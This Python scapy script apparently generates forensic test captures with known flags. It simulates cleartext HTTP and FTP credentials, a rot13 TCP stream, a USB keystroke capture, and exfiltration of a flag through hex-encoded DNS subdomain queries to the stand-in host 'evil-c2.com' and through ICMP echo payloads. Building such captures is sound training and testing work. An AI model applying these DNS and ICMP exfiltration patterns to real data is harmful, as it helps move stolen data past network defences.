"""Generate test pcaps with known flags.

net.pcap : HTTP Basic auth + file download, FTP creds, DNS exfil (hex labels),
           ICMP exfil, a TCP stream with a rot13 flag.
usb.pcap : USBPcap keyboard capture typing a flag.
"""
import base64
import codecs
import struct
import sys

from scapy.all import DNS, DNSQR, ICMP, IP, TCP, UDP, Ether, Raw, wrpcap

OUT = sys.argv[1]
pkts = []
t = [1700000000.0]


def stamp(p):
    t[0] += 0.01
    p.time = t[0]
    return p


def session(cli, srv, sport, dport, exchanges):
    """exchanges: list of (direction, payload) with direction 'c' or 's'."""
    cs, ss = 1000, 5000
    e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
    pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="S", seq=cs)))
    pkts.append(stamp(e / IP(src=srv, dst=cli) / TCP(sport=dport, dport=sport, flags="SA", seq=ss, ack=cs + 1)))
    cs += 1
    ss += 1
    pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="A", seq=cs, ack=ss)))
    for d, data in exchanges:
        if d == "c":
            pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="PA", seq=cs, ack=ss) / Raw(data)))
            cs += len(data)
            pkts.append(stamp(e / IP(src=srv, dst=cli) / TCP(sport=dport, dport=sport, flags="A", seq=ss, ack=cs)))
        else:
            pkts.append(stamp(e / IP(src=srv, dst=cli) / TCP(sport=dport, dport=sport, flags="PA", seq=ss, ack=cs) / Raw(data)))
            ss += len(data)
            pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="A", seq=cs, ack=ss)))
    pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="FA", seq=cs, ack=ss)))
    pkts.append(stamp(e / IP(src=srv, dst=cli) / TCP(sport=dport, dport=sport, flags="FA", seq=ss, ack=cs + 1)))
    pkts.append(stamp(e / IP(src=cli, dst=srv) / TCP(sport=sport, dport=dport, flags="A", seq=cs + 1, ack=ss + 1)))


C, S = "10.0.0.5", "10.0.0.80"

# 1. HTTP basic auth + download of a file containing a base64 flag
auth = base64.b64encode(b"admin:Sup3rS3cret").decode()
body = b"secret file\n" + base64.b64encode(b"flag{http_export_object}") + b"\n"
session(C, S, 40001, 80, [
    ("c", f"GET /files/secret.txt HTTP/1.1\r\nHost: intranet.local\r\nAuthorization: Basic {auth}\r\nUser-Agent: curl/8.0\r\n\r\n".encode()),
    ("s", b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n" % len(body) + body),
])

# 2. FTP clear-text creds
session(C, S, 40002, 21, [
    ("s", b"220 FTP ready\r\n"), ("c", b"USER bob\r\n"), ("s", b"331 Password required\r\n"),
    ("c", b"PASS hunter2\r\n"), ("s", b"230 Logged in\r\n"), ("c", b"QUIT\r\n"), ("s", b"221 Bye\r\n"),
])

# 3. Raw TCP stream with a rot13 flag (only visible via stream follow)
session(C, S, 40003, 4444, [
    ("c", b"hello\n"), ("s", codecs.encode("the key is flag{tcp_stream_rot13}", "rot13").encode() + b"\n"),
])

# 4. DNS exfil: hex of the flag split in 16-char labels
secret = b"flag{dns_exfiltration_via_subdomains}".hex()
for i in range(0, len(secret), 16):
    q = f"{secret[i:i + 16]}.x.evil-c2.com"
    pkts.append(stamp(Ether() / IP(src=C, dst="8.8.8.8") / UDP(sport=50000 + i, dport=53) / DNS(rd=1, qd=DNSQR(qname=q))))

# 5. ICMP exfil, 4 bytes per echo request
data = b"flag{icmp_tunnel}"
for i in range(0, len(data), 4):
    pkts.append(stamp(Ether() / IP(src=C, dst="1.2.3.4") / ICMP(type=8, id=1, seq=i) / Raw(data[i:i + 4])))

wrpcap(OUT + "/net.pcap", pkts)

# ---- USB keyboard capture (LINKTYPE_USBPCAP = 249) ----
KEYS = {c: (4 + i, False) for i, c in enumerate("abcdefghijklmnopqrstuvwxyz")}
KEYS.update({c.upper(): (4 + i, True) for i, c in enumerate("abcdefghijklmnopqrstuvwxyz")})
KEYS.update({"1": (30, False), "2": (31, False), "3": (32, False), "0": (39, False),
             "_": (45, True), "{": (47, True), "}": (48, True), "\n": (40, False)})
text = "flag{usb_k3yb0ard_1s_l0gged}\n"

usb = []
ts = 1700000100.0


def usbpcap(data):
    # USBPcap header (27 bytes): headerLen, irpId, status, function, info, bus, device,
    # endpoint, transfer(1 = interrupt), dataLength
    hdr = struct.pack("<HQIHBHHBBI", 27, 0, 0, 9, 1, 1, 3, 0x81, 1, len(data))
    return hdr + data


for ch in text:
    code, shift = KEYS[ch]
    usb.append(usbpcap(bytes([0x02 if shift else 0, 0, code, 0, 0, 0, 0, 0])))
    usb.append(usbpcap(bytes(8)))
# add a backspace: type 'x' then delete it
usb.insert(0, usbpcap(bytes(8)))
usb.insert(0, usbpcap(bytes([0, 0, 42, 0, 0, 0, 0, 0])))
usb.insert(0, usbpcap(bytes(8)))
usb.insert(0, usbpcap(bytes([0, 0, 27, 0, 0, 0, 0, 0])))

with open(OUT + "/usb.pcap", "wb") as fh:
    fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 249))
    for i, d in enumerate(usb):
        tsec = ts + i * 0.05
        fh.write(struct.pack("<IIII", int(tsec), int((tsec % 1) * 1e6), len(d), len(d)) + d)
print("pcaps written")
